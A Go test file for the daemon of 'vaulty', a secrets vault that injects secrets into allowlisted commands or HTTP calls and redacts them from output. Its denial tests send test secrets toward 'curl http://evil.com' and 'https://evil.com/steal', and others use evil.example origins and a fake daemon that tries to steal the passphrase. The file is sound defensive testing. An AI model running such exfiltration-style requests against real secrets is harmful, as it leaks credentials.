package daemon

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"filippo.io/age"

	"github.com/djtouchette/vaulty/internal/policy"
	"github.com/djtouchette/vaulty/internal/vault"
)

// echoEnvCmd is a command that prints a variable. Allowed commands run without a
// shell and Windows has no echo program, so the test binary stands in for one.
func echoEnvCmd(varName string) string { return testBinary() + " print-env " + varName }

func testBinary() string {
	exe, err := os.Executable()
	if err != nil {
		panic(err)
	}
	return exe
}

func TestMain(m *testing.M) {
	if len(os.Args) == 3 && os.Args[1] == "print-env" {
		fmt.Println(os.Getenv(os.Args[2]))
		return
	}
	os.Exit(m.Run())
}

func setupTestDaemon(t *testing.T) *Daemon {
	t.Helper()

	dir := t.TempDir()
	vaultPath := filepath.Join(dir, "test.age")
	pass := "testpass"

	vault.Create(vaultPath, pass)
	v, _ := vault.Open(vaultPath, pass)
	v.Set("API_KEY", "sk_test_secret123")
	v.Set("DB_URL", "postgres://user:pass@localhost/db")

	cfg := &policy.Config{
		Vault: policy.VaultConfig{
			Path:        vaultPath,
			IdleTimeout: "1h",
			Socket:      filepath.Join(dir, "vaulty.sock"),
			HTTPPort:    0,
		},
		Secrets: map[string]policy.SecretPolicy{
			"API_KEY": {
				AllowedDomains: []string{"api.example.com"},
				InjectAs:       "bearer",
			},
			"DB_URL": {
				AllowedCommands: []string{testBinary(), "psql"},
				InjectAs:        "env",
			},
		},
	}

	vaults := map[string]*vault.Vault{"": v}
	d, err := New(vaults, cfg)
	if err != nil {
		t.Fatalf("New daemon: %v", err)
	}
	d.pidPath = filepath.Join(dir, "vaulty.pid")
	t.Cleanup(func() { d.zero() })

	return d
}

func TestDaemonHandleList(t *testing.T) {
	d := setupTestDaemon(t)
	resp := d.handleList()

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if len(resp.SecretList) != 2 {
		t.Errorf("expected 2 secrets, got %d", len(resp.SecretList))
	}

	found := make(map[string]bool)
	for _, s := range resp.SecretList {
		found[s.Name] = true
	}
	if !found["API_KEY"] || !found["DB_URL"] {
		t.Errorf("missing expected secrets: %v", resp.SecretList)
	}
}

func TestDaemonHandleExec(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("DB_URL"),
		Secrets: []string{"DB_URL"},
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}

	if strings.Contains(resp.Stdout, "postgres://") {
		t.Error("stdout should not contain raw secret")
	}
	if !strings.Contains(resp.Stdout, "[VAULTY:DB_URL]") {
		t.Errorf("stdout should contain redacted placeholder, got %q", resp.Stdout)
	}
}

func TestDaemonHandleExecDenied(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleExec(context.Background(), Request{
		Command: "curl http://evil.com",
		Secrets: []string{"DB_URL"},
	})

	if resp.OK {
		t.Error("expected denial")
	}
	if !strings.Contains(resp.Error, "not in allowlist") {
		t.Errorf("error should mention allowlist, got %q", resp.Error)
	}
}

func TestDaemonHandleProxyDenied(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleProxy(Request{
		Method: "GET",
		URL:    "https://evil.com/steal",
		Secret: "API_KEY",
	})

	if resp.OK {
		t.Error("expected denial for wrong domain")
	}
	if !strings.Contains(resp.Error, "not in allowlist") {
		t.Errorf("error = %q", resp.Error)
	}
}

func TestDaemonHandleProxy(t *testing.T) {
	// Set up a test HTTP server
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		auth := r.Header.Get("Authorization")
		if auth != "Bearer sk_test_secret123" {
			t.Errorf("auth = %q", auth)
		}
		w.WriteHeader(200)
		w.Write([]byte(`{"status":"ok"}`))
	}))
	defer server.Close()

	d := setupTestDaemon(t)
	// Override policy to allow test server domain
	d.config.Secrets["API_KEY"] = policy.SecretPolicy{
		AllowedDomains: []string{"127.0.0.1"},
		InjectAs:       "bearer",
	}

	resp := d.handleProxy(Request{
		Method: "GET",
		URL:    server.URL + "/v1/test",
		Secret: "API_KEY",
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if resp.Status != 200 {
		t.Errorf("status = %d, want 200", resp.Status)
	}
}

func TestDaemonHTTPEndpoint(t *testing.T) {
	d := setupTestDaemon(t)

	mux := http.NewServeMux()
	mux.HandleFunc("/v1/request", d.handleRequest)

	ts := httptest.NewServer(mux)
	defer ts.Close()

	// Test list via HTTP
	reqBody, _ := json.Marshal(Request{Action: "list"})
	resp, err := http.Post(ts.URL+"/v1/request", "application/json", strings.NewReader(string(reqBody)))
	if err != nil {
		t.Fatalf("POST: %v", err)
	}
	defer resp.Body.Close()

	var daemonResp Response
	json.NewDecoder(resp.Body).Decode(&daemonResp)

	if !daemonResp.OK {
		t.Errorf("expected OK, got error: %s", daemonResp.Error)
	}
	if len(daemonResp.SecretList) != 2 {
		t.Errorf("expected 2 secrets, got %d", len(daemonResp.SecretList))
	}
}

func setupMultiVaultDaemon(t *testing.T) *Daemon {
	t.Helper()

	dir := t.TempDir()
	pass := "testpass"

	// Create default vault
	defaultPath := filepath.Join(dir, "vault.age")
	vault.Create(defaultPath, pass)
	defaultVault, _ := vault.Open(defaultPath, pass)
	defaultVault.Set("DEFAULT_KEY", "default-secret")

	// Create staging vault
	stagingPath := filepath.Join(dir, "vaults", "staging.age")
	vault.Create(stagingPath, pass)
	stagingVault, _ := vault.Open(stagingPath, pass)
	stagingVault.Set("STAGING_KEY", "staging-secret")

	cfg := &policy.Config{
		Vault: policy.VaultConfig{
			Path:        defaultPath,
			IdleTimeout: "1h",
			Socket:      filepath.Join(dir, "vaulty.sock"),
			HTTPPort:    0,
		},
		Secrets: map[string]policy.SecretPolicy{
			"DEFAULT_KEY": {
				AllowedDomains: []string{"api.example.com"},
				InjectAs:       "bearer",
			},
			"STAGING_KEY": {
				AllowedDomains: []string{"staging.example.com"},
				InjectAs:       "bearer",
				Vault:          "staging",
			},
		},
	}

	vaults := map[string]*vault.Vault{
		"":        defaultVault,
		"staging": stagingVault,
	}

	d, err := New(vaults, cfg)
	if err != nil {
		t.Fatalf("New multi-vault daemon: %v", err)
	}
	d.pidPath = filepath.Join(dir, "vaulty.pid")
	t.Cleanup(func() { d.zero() })

	return d
}

func TestMultiVaultHandleList(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	resp := d.handleList()

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if len(resp.SecretList) != 2 {
		t.Errorf("expected 2 secrets across vaults, got %d", len(resp.SecretList))
	}

	found := make(map[string]string) // name -> vault
	for _, s := range resp.SecretList {
		found[s.Name] = s.Vault
	}
	if _, ok := found["DEFAULT_KEY"]; !ok {
		t.Error("missing DEFAULT_KEY in list")
	}
	if found["DEFAULT_KEY"] != "" {
		t.Errorf("DEFAULT_KEY vault = %q, want empty (default)", found["DEFAULT_KEY"])
	}
	if found["STAGING_KEY"] != "staging" {
		t.Errorf("STAGING_KEY vault = %q, want staging", found["STAGING_KEY"])
	}
}

func TestMultiVaultHandleExec(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	// Request a secret from the staging vault via policy vault field
	d.config.Secrets["STAGING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
		Vault:           "staging",
	}

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("STAGING_KEY"),
		Secrets: []string{"STAGING_KEY"},
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if !strings.Contains(resp.Stdout, "[VAULTY:STAGING_KEY]") {
		t.Errorf("stdout should contain redacted placeholder, got %q", resp.Stdout)
	}
}

func TestMultiVaultHandleExecExplicitVault(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	// Use explicit vault in request (overrides policy)
	d.config.Secrets["STAGING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
	}

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("STAGING_KEY"),
		Secrets: []string{"STAGING_KEY"},
		Vault:   "staging",
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
}

func TestMultiVaultNotLoaded(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	d.config.Secrets["MISSING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
	}

	// Request a vault that doesn't exist
	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("MISSING_KEY"),
		Secrets: []string{"MISSING_KEY"},
		Vault:   "production",
	})

	if resp.OK {
		t.Error("expected error for missing vault")
	}
	if !strings.Contains(resp.Error, "not loaded") {
		t.Errorf("error should mention vault not loaded, got %q", resp.Error)
	}
}

func TestDaemonRunAndStop(t *testing.T) {
	d := setupTestDaemon(t)

	ctx, cancel := context.WithTimeout(context.Background(), 500*time.Millisecond)
	defer cancel()

	err := d.Run(ctx)
	if err != nil {
		t.Fatalf("Run: %v", err)
	}
}

func post(t *testing.T, h http.Handler, token string, headers map[string]string, req Request) (int, Response) {
	t.Helper()
	body, _ := json.Marshal(req)
	r := httptest.NewRequest("POST", "http://127.0.0.1:19876/v1/request", strings.NewReader(string(body)))
	if token != "" {
		r.Header.Set("Authorization", "Bearer "+token)
	}
	for k, v := range headers {
		if k == "Host" {
			r.Host = v
		} else {
			r.Header.Set(k, v)
		}
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	var resp Response
	json.Unmarshal(w.Body.Bytes(), &resp)
	return w.Code, resp
}

// Any web page can post to a localhost port, so the port must not trust it.
func TestHTTPListenerNeedsToken(t *testing.T) {
	d := setupTestDaemon(t)
	h := requireToken("right", http.HandlerFunc(d.handleRequest))
	for _, tt := range []struct {
		name, token string
		headers     map[string]string
		want        int
	}{
		{"no token", "", nil, 401},
		{"wrong token", "wrong", nil, 401},
		{"web page", "right", map[string]string{"Origin": "https://evil.example"}, 403},
		{"rebound host", "right", map[string]string{"Host": "evil.example:19876"}, 403},
		{"token", "right", nil, 200},
	} {
		if code, _ := post(t, h, tt.token, tt.headers, Request{Action: "list"}); code != tt.want {
			t.Errorf("%s: status %d, want %d", tt.name, code, tt.want)
		}
	}
}

func TestDomainOnlySecretCannotBeUsedByCommand(t *testing.T) {
	d := setupTestDaemon(t)
	resp := d.handleExec(context.Background(), Request{Command: echoEnvCmd("API_KEY"), Secrets: []string{"API_KEY"}})
	if resp.OK || !strings.Contains(resp.Error, "limited to HTTP requests") {
		t.Errorf("got %+v", resp)
	}
}

func TestAlsoInject(t *testing.T) {
	d := setupTestDaemon(t)
	sp := d.config.Secrets["DB_URL"]
	sp.AlsoInject = []string{"DB_NAME"}
	d.config.Secrets["DB_URL"] = sp
	d.vaults[""].Set("DB_NAME", "orders-production")
	req := Request{Command: echoEnvCmd("DB_NAME"), Secrets: []string{"DB_URL"}}

	d.redactor = newRedactor(d.vaults)
	if resp := d.handleExec(context.Background(), req); !resp.OK || !strings.Contains(resp.Stdout, "[VAULTY:DB_NAME]") {
		t.Errorf("DB_NAME was not injected: %+v", resp)
	}
	alone := Request{Command: echoEnvCmd("DB_NAME"), Secrets: []string{"DB_NAME"}}
	if resp := d.handleExec(context.Background(), alone); resp.OK || !strings.Contains(resp.Error, "no policy") {
		t.Errorf("on its own it needs a policy, got %+v", resp)
	}
	d.config.Secrets["DB_NAME"] = policy.SecretPolicy{AllowedCommands: []string{"psql"}}
	if resp := d.handleExec(context.Background(), req); resp.OK {
		t.Error("a policy of its own must still apply")
	}
}

// reload plays the caller's side against d directly.
func reload(d *Daemon, src Source, all bool, names ...string) (*Response, error) {
	srv := httptest.NewServer(http.HandlerFunc(d.handleRequest))
	defer srv.Close()
	return (&Client{httpClient: srv.Client(), baseURL: srv.URL}).Reload(src, all, names)
}

func TestReload(t *testing.T) {
	d := setupTestDaemon(t)
	path := vault.AbsPath(d.config.Vault.Path)
	good := Source{Path: path, Passphrase: "testpass"}
	d.SetSource("", good)
	d.configPath = filepath.Join(filepath.Dir(path), "vaulty.toml")
	// The agent has widened DB_URL in the file; the user is adding NEW_KEY.
	toml := "[secrets.NEW_KEY]\nallowed_commands = ['" + testBinary() + "']\n[secrets.DB_URL]\n"
	if err := os.WriteFile(d.configPath, []byte(toml), 0600); err != nil {
		t.Fatal(err)
	}
	v, _ := vault.Open(path, "testpass")
	v.Set("NEW_KEY", "new-secret-value")
	v.Set("DB_URL", "postgres://db")
	if err := v.Save(path, "testpass"); err != nil {
		t.Fatal(err)
	}
	use := Request{Command: echoEnvCmd("NEW_KEY"), Secrets: []string{"NEW_KEY"}}

	if _, err := reload(d, Source{Path: path, Passphrase: "guess"}, true); err == nil {
		t.Fatal("reload accepted a wrong passphrase")
	}
	d.handleReload(Request{VaultPath: path})
	if resp := d.handleReload(Request{VaultPath: path, ReloadAll: true, Proof: "00"}); resp.OK {
		t.Fatal("reload accepted a made-up proof")
	}
	if resp := d.handleExec(context.Background(), use); resp.OK {
		t.Fatal("a refused reload still changed what is allowed")
	}

	if _, err := reload(d, good, false, "NEW_KEY"); err != nil {
		t.Fatal(err)
	}
	resp := d.handleExec(context.Background(), use)
	if !resp.OK || !strings.Contains(resp.Stdout, "[VAULTY:NEW_KEY]") {
		t.Errorf("new secret unusable or not redacted: %+v", resp)
	}
	if len(d.config.GetSecretPolicy("DB_URL").AllowedCommands) == 0 {
		t.Error("changing one secret also applied an edit to another")
	}

	got, err := reload(d, good, true)
	if err != nil {
		t.Fatal(err)
	}
	if len(d.config.GetSecretPolicy("DB_URL").AllowedCommands) != 0 || !strings.Contains(strings.Join(got.Changes, "\n"), "DB_URL: the commands") {
		t.Errorf("a full reload should apply and report every change: %q", got.Changes)
	}
}

// A proof is for exactly what was asked.
func TestReloadProofCoversTheRequest(t *testing.T) {
	d := setupTestDaemon(t)
	path := vault.AbsPath(d.config.Vault.Path)
	d.SetSource("", Source{Path: path, Passphrase: "testpass"})
	resp := d.handleReload(Request{VaultPath: path})
	plain, err := vault.Decrypt("testpass", resp.Challenge)
	if err != nil {
		t.Fatal(err)
	}
	proof := reloadProof(string(plain), Request{VaultPath: path, Secrets: []string{"DB_URL"}})
	if resp := d.handleReload(Request{VaultPath: path, ReloadAll: true, Proof: proof}); resp.OK {
		t.Error("a proof for one secret was accepted for all")
	}
}

// A fake daemon must learn nothing: not the passphrase, and not the contents of
// something it asks the caller to decrypt.
func TestFakeDaemonLearnsNothing(t *testing.T) {
	const pass = "correct-horse"
	path := filepath.Join(t.TempDir(), "v.age")
	if err := vault.Create(path, pass); err != nil {
		t.Fatal(err)
	}
	stolen, _ := os.ReadFile(path)
	var seen strings.Builder
	calls := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		calls++
		body, _ := io.ReadAll(r.Body)
		seen.Write(body)
		json.NewEncoder(w).Encode(Response{OK: true, Challenge: stolen})
	}))
	defer srv.Close()
	c := &Client{httpClient: srv.Client(), baseURL: srv.URL}
	if _, err := c.Reload(Source{Path: path, Passphrase: pass}, true, nil); err == nil || calls != 1 {
		t.Errorf("the caller answered a challenge that was the vault itself (calls %d, err %v)", calls, err)
	}
	if strings.Contains(seen.String(), pass) {
		t.Error("the passphrase was sent")
	}
}

func TestReloadWithIdentity(t *testing.T) {
	d := setupTestDaemon(t)
	id, err := age.GenerateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	keyFile, path := filepath.Join(dir, "key.txt"), filepath.Join(dir, "v.age")
	if err := os.WriteFile(keyFile, []byte(id.String()), 0600); err != nil {
		t.Fatal(err)
	}
	if err := vault.AddRecipient(path, id.Recipient().String()); err != nil {
		t.Fatal(err)
	}
	if err := d.vaults[""].Save(path, ""); err != nil {
		t.Fatal(err)
	}
	src := Source{Path: path, Identity: keyFile}
	d.SetSource("", src)
	if _, err := reload(d, src, true); err != nil {
		t.Error(err)
	}
}

// Opening one vault must not be a way to loosen the limits of another.
func TestReloadKeepsOtherVaultsPolicies(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	src := Source{Path: filepath.Join(filepath.Dir(d.config.Vault.Path), "vaults", "staging.age"), Passphrase: "testpass"}
	d.SetSource("staging", src)
	d.configPath = filepath.Join(t.TempDir(), "vaulty.toml")
	if err := os.WriteFile(d.configPath, []byte("[secrets.DEFAULT_KEY]\n[secrets.STAGING_KEY]\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if _, err := reload(d, src, true); err != nil {
		t.Fatal(err)
	}
	if got := d.config.GetSecretPolicy("DEFAULT_KEY").AllowedDomains; len(got) != 1 {
		t.Errorf("DEFAULT_KEY lost its limits: %v", got)
	}
}

func TestRedactsSameNameInTwoVaults(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	d.vaults["staging"].Set("DEFAULT_KEY", "the-staging-one")
	got := newRedactor(d.vaults).RedactString("default-secret the-staging-one")
	if strings.Contains(got, "secret") || strings.Contains(got, "staging") {
		t.Errorf("got %q", got)
	}
}

func TestInvalidIdleTimeout(t *testing.T) {
	cfg := &policy.Config{Vault: policy.VaultConfig{IdleTimeout: "8 hours"}}
	if _, err := New(map[string]*vault.Vault{}, cfg); err == nil {
		t.Error("a mistyped idle_timeout should be reported, not ignored")
	}
}

func TestIsProcessAlive(t *testing.T) {
	if !IsProcessAlive(os.Getpid()) {
		t.Error("this process is alive")
	}
}
